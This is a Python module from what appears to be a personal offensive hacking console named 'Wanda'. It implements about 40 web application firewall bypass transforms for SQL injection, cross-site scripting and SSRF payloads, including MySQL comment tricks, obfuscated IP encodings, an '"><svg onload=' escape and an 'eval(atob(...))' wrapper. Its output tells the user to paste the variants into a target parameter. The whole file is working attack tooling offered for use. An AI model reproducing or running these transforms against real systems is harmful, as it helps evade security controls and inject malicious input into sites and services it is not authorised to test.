# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/util_waf_bypass.py — NEW FILE. 40+ WAF bypass tamper scripts.
import urllib.parse
import base64
import random
import re
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "util_waf_bypass",
    "category": "util",
    "description": "WAF bypass — 40+ tamper transforms, encoding, case, comments",
    "short_desc": "WAF bypass transforms",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "PAYLOAD": "",
    "TECHNIQUE": "all",    # all | sql | xss | lfi | ssrf | cmd | custom
    "SHOW_ALL": "no",
}
REQUIRED = ["PAYLOAD"]


def _t_char_case(s):
    """Random case variation."""
    return "".join(c.upper() if random.randint(0, 1) else c.lower() for c in s)


def _t_sql_comments(s):
    """Space → inline comments (MySQL)."""
    return re.sub(r"\s+", "/**/", s)


def _t_mysql_versioned(s):
    """Insert MySQL versioned comments."""
    return s.replace("SELECT", "/*!50000SELECT*/").replace("UNION", "/*!50000UNION*/")


def _t_url_enc(s):
    return urllib.parse.quote(s, safe="")


def _t_double_url_enc(s):
    return urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")


def _t_hex_enc(s):
    return "0x" + s.encode().hex()


def _t_html_entity(s):
    return "".join(f"&#{ord(c)};" for c in s)


def _t_unicode_esc(s):
    return "".join(f"\\u{ord(c):04x}" for c in s)


def _t_percent_u(s):
    return "".join(f"%u{ord(c):04x}" for c in s)


def _t_whitespace_alt(s):
    """Replace space with %09/tab."""
    return s.replace(" ", "%09")


def _t_newline_alt(s):
    return s.replace(" ", "%0a")


def _t_cr_alt(s):
    return s.replace(" ", "%0d")


def _t_plus_space(s):
    return s.replace(" ", "+")


def _t_null_inject(s):
    return "%00" + s


def _t_backslash(s):
    return s.replace("'", "\\'")


def _t_double_slash(s):
    """Bypass protocol checks in SSRF."""
    return s.replace("http://", "http:\\\\/").replace("https://", "https:\\\\/")


def _t_octal_ip(s):
    """Convert IP octets to octal (SSRF)."""
    def _to_oct(m):
        return ".".join(f"0{oct(int(x))[2:]}" for x in m.group(0).split("."))
    return re.sub(r"\d+\.\d+\.\d+\.\d+", _to_oct, s)


def _t_decimal_ip(s):
    """Convert IP to decimal (SSRF)."""
    def _to_dec(m):
        parts = m.group(0).split(".")
        num = (int(parts[0]) << 24) + (int(parts[1]) << 16) + (int(parts[2]) << 8) + int(parts[3])
        return str(num)
    return re.sub(r"\d+\.\d+\.\d+\.\d+", _to_dec, s)


def _t_ipv6_notation(s):
    """IPv4 → IPv6-mapped."""
    def _to_v6(m):
        return "[::ffff:" + m.group(0) + "]"
    return re.sub(r"\d+\.\d+\.\d+\.\d+", _to_v6, s)


def _t_xss_split(s):
    """Split XSS tag with null/comments."""
    return s.replace("<", "<\x00").replace("script", "scr<!-- -->ipt")


def _t_xss_backtick(s):
    return s.replace("(", "`").replace(")", "`")


def _t_xss_html_entity(s):
    """Replace script keyword with HTML entity encoding."""
    return s.replace("script", "&#115;cript").replace("alert", "&#97;lert")


def _t_json_unicode(s):
    """JSON-style unicode escapes."""
    return "".join(f"\\u{ord(c):04x}" for c in s)


def _t_attr_escape(s):
    """Escape into HTML attribute."""
    return '"><svg onload=' + s + '>'


def _t_double_encode_mixed(s):
    """Partial URL encode — mix of encoded and plain."""
    return "".join(c if random.random() < 0.5 else f"%{ord(c):02x}" for c in s)


def _t_base64_wrap(s):
    """Base64 wrap with delimiter."""
    b64 = base64.b64encode(s.encode()).decode()
    return f"eval(atob('{b64}'))"


def _t_sql_comment_mid(s):
    """Insert SQL comments in key words."""
    for word in ("UNION", "SELECT", "FROM", "WHERE", "AND", "OR"):
        s = s.replace(word, word[0] + "/**/" + word[1:])
    return s


def _t_sql_or_bypass(s):
    """Replace OR with || or &&."""
    return s.replace(" OR ", " || ").replace(" AND ", " && ")


def _t_dot_no_extension(s):
    """Replace . with %2e."""
    return s.replace(".", "%2e")


def _t_trailing_dot(s):
    """Add trailing dot to bypass hostname checks."""
    if "/" in s:
        parts = s.split("/", 1)
        return parts[0] + "./" + parts[1]
    return s + "."


def _t_lowercase_scheme(s):
    return s.replace("HTTP", "http").replace("HTTPS", "https")


def _t_uppercase_scheme(s):
    return s.replace("http://", "HTTP://").replace("https://", "HTTPS://")


def _t_userinfo_bypass(s):
    """Add fake userinfo to URL."""
    return s.replace("http://", "http://wanda@").replace("https://", "https://wanda@")


def _t_semicolon_sql(s):
    """Semicolon-based injection."""
    return s.replace("'", "';--")


def _t_backslash_unicode(s):
    return s.replace("\\", "\\\\")


def _t_double_quote(s):
    return s.replace('"', '\\"')


def _t_swap_operators(s):
    """Replace = with LIKE (SQL)."""
    return s.replace("=", " LIKE ")


def _t_encode_parens(s):
    """Encode SQL parens."""
    return s.replace("(", "%28").replace(")", "%29")


def _t_sql_newline_sep(s):
    """Replace space with newline."""
    return s.replace(" ", "%0a")


def _t_comment_suffix(s):
    """Append /* */"""
    return s + "/*"


# Tag each technique
TECHNIQUES = {
    "case": (_t_char_case, "case"),
    "sql_comments": (_t_sql_comments, "sql"),
    "mysql_versioned": (_t_mysql_versioned, "sql"),
    "url_enc": (_t_url_enc, "general"),
    "double_url_enc": (_t_double_url_enc, "general"),
    "hex_enc": (_t_hex_enc, "sql"),
    "html_entity": (_t_html_entity, "xss"),
    "unicode_esc": (_t_unicode_esc, "general"),
    "percent_u": (_t_percent_u, "general"),
    "whitespace_tab": (_t_whitespace_alt, "general"),
    "newline": (_t_newline_alt, "general"),
    "cr": (_t_cr_alt, "general"),
    "plus_space": (_t_plus_space, "general"),
    "null_byte": (_t_null_inject, "general"),
    "backslash": (_t_backslash, "general"),
    "double_slash": (_t_double_slash, "ssrf"),
    "octal_ip": (_t_octal_ip, "ssrf"),
    "decimal_ip": (_t_decimal_ip, "ssrf"),
    "ipv6_notation": (_t_ipv6_notation, "ssrf"),
    "xss_split": (_t_xss_split, "xss"),
    "xss_backtick": (_t_xss_backtick, "xss"),
    "xss_html_entity": (_t_xss_html_entity, "xss"),
    "json_unicode": (_t_json_unicode, "general"),
    "double_encode_mixed": (_t_double_encode_mixed, "general"),
    "base64_wrap": (_t_base64_wrap, "xss"),
    "sql_comment_mid": (_t_sql_comment_mid, "sql"),
    "sql_or_alt": (_t_sql_or_bypass, "sql"),
    "dot_no_ext": (_t_dot_no_extension, "general"),
    "trailing_dot": (_t_trailing_dot, "ssrf"),
    "lowercase_scheme": (_t_lowercase_scheme, "ssrf"),
    "uppercase_scheme": (_t_uppercase_scheme, "ssrf"),
    "userinfo_bypass": (_t_userinfo_bypass, "ssrf"),
    "semicolon_sql": (_t_semicolon_sql, "sql"),
    "swap_operators": (_t_swap_operators, "sql"),
    "encode_parens": (_t_encode_parens, "sql"),
    "sql_newline": (_t_sql_newline_sep, "sql"),
    "comment_suffix": (_t_comment_suffix, "sql"),
    "double_quote": (_t_double_quote, "general"),
    "backslash_unicode": (_t_backslash_unicode, "general"),
    "attr_escape": (_t_attr_escape, "xss"),
}


def run(options, findings=None):
    payload = options["PAYLOAD"]
    tech = options.get("TECHNIQUE", "all").lower()
    show_all = options.get("SHOW_ALL", "no").lower() == "yes"

    module("WAF BYPASS TRANSFORMS")
    info(f"Original payload: {payload[:100]}")
    info(f"Technique: {tech}")

    # filter by technique tag
    applicable = []
    for name, (fn, tag) in TECHNIQUES.items():
        if tech == "all" or tag == tech:
            applicable.append((name, fn, tag))

    info(f"Applicable transforms: {len(applicable)}")

    divider()
    print(f"{'TECHNIQUE':<22} {'RESULT'}")
    print("-" * 90)
    for name, fn, tag in applicable:
        try:
            result = fn(payload)
            if show_all:
                print(f"{C.CYAN}{name:<22}{C.RESET} {result}")
            else:
                print(f"{C.CYAN}{name:<22}{C.RESET} {result[:80]}{'...' if len(result) > 80 else ''}")
        except Exception as e:
            warn(f"{name}: error — {e}")

    divider()
    info("usage:")
    info("  take a variant + paste into target param")
    info("  combine: apply 2-3 transforms in sequence")
    info("  TECHNIQUE=sql → SQL-specific transforms")
    info("  TECHNIQUE=xss → XSS-specific")
    info("  TECHNIQUE=ssrf → SSRF bypasses (IP variations)")

    success(f"WAF bypass transforms ready — {len(applicable)} variants")
